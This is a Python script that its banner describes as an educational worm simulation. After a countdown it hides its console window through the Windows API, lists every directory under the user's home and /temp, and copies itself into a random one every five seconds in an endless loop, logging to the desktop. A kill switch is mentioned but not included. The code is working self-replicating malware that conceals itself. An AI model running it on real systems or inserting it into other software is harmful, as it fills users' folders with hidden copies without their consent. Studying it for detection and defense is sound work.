import shutil
import time
import logging
import os
import ctypes # Required to talk to Windows API
from pathlib import Path
import random

# --- CONFIGURATION ---
LOG_FILENAME = "Replication_Log.txt"
DELAY_SECONDS = 5 

def setup_logger(log_file_path):
    """
    Configures the logging module.
    """
    logging.basicConfig(
        filename=log_file_path,
        filemode='a', 
        level=logging.INFO,
        format="%(asctime)s - %(levelname)s - %(message)s",
        datefmt="%Y-%m-%d %H:%M:%S"
    )

def print_banner():
    """
    Prints a banner.
    """
    # Clear screen first
    os.system('cls' if os.name == 'nt' else 'clear')
    
    banner = r"""
    =============================================================

        ░██       ░██   ░██████   ░█████████  ░███     ░███ 
        ░██       ░██  ░██   ░██  ░██     ░██ ░████   ░████ 
        ░██  ░██  ░██ ░██     ░██ ░██     ░██ ░██░██ ░██░██ 
        ░██ ░████ ░██ ░██     ░██ ░█████████  ░██ ░████ ░██ 
        ░██░██ ░██░██ ░██     ░██ ░██   ░██   ░██  ░██  ░██ 
        ░████   ░████  ░██   ░██  ░██    ░██  ░██       ░██ 
        ░███     ░███   ░██████   ░██     ░██ ░██       ░██ 
                                                            
    =============================================================
    A self-replicating program designed to simulate worm-like behavior.
    Built to understand malicious software architecture and explore detection and defense techniques.

    +----------------------------------------------------------------------------+
    | NOTE: The program continues running until terminated with the kill_switch  |
    |       tool.                                                                |
    +----------------------------------------------------------------------------+

    =============================================================
    """
    print(banner)

def hide_console_window():
    """
    Uses Windows API to hide the console window.
    """
    if os.name == 'nt': # Only works on Windows
        try:
            # Get the handle (ID) of the current console window
            window_handle = ctypes.windll.kernel32.GetConsoleWindow()
            
            # 0 = SW_HIDE (Hide the window)
            # 5 = SW_SHOW (Show the window)
            if window_handle != 0:
                ctypes.windll.user32.ShowWindow(window_handle, 0)
                logging.info("Console window hidden successfully.")
        except Exception as e:
            logging.error(f"Failed to hide window: {e}")
    else:
        print("Window hiding is only supported on Windows.")

def replicate_self(filepath):
    """
    Copies the running script to the system's random directory that is user safe.
    """
    try:
        current_script_path = Path(__file__).resolve()
        filepath=Path(filepath)
        unique_name = f"replicated_{int(time.time())}.py"
        destination_path = filepath / unique_name

        shutil.copy(current_script_path, destination_path)
        
        logging.info(f"Replication successful. New copy at: {destination_path}")
        
    except Exception as e:
        logging.error(f"Replication failed: {e}")

def secret_location():
    CANDIDATE_ROOTS =[str(Path.home()),'/temp',]
    all_directories=[]
    for root in CANDIDATE_ROOTS:
        for current, dirs, files in os.walk(root):
            for d in dirs:
                all_directories.append(os.path.join(current,d))

    # print(random.choice(all_directories))
    return all_directories


def main():
    # 1. Setup Logging
    desktop_path = Path.home() / "Desktop"
    log_file = desktop_path / LOG_FILENAME
    setup_logger(log_file)
    
    logging.info("--- Program Started: Initialization Phase ---")

    # 2. The "Reveal" - Show Banner
    print_banner()

    # 3. The "Tension" - 10 Second Countdown
    print("\nInitializing background services...")
    for i in range(10, 0, -1):
        print(f"Auto-hide in {i} seconds...", end='\r') # \r overwrites the line
        time.sleep(1)
    
    print("\n\n[+] Configuration Complete. Entering background mode.")
    time.sleep(1)

    # 4. The "Disappear" - Hide the Window
    hide_console_window()

    # 5. The Loop - Run forever in the background
    logging.info("Entering main replication loop (Hidden Mode).")
    possibilities=secret_location()
    
    try:
        while True:
            t=random.choice(possibilities)
            replicate_self(t)
            time.sleep(DELAY_SECONDS)
            
    except KeyboardInterrupt:
        # Note: User can't easily Ctrl+C if the window is hidden!
        # They must use the Kill Switch.
        logging.warning("Program stopped.")
    except Exception as e:
        logging.critical(f"Unexpected crash: {e}")

if __name__ == "__main__":
    main()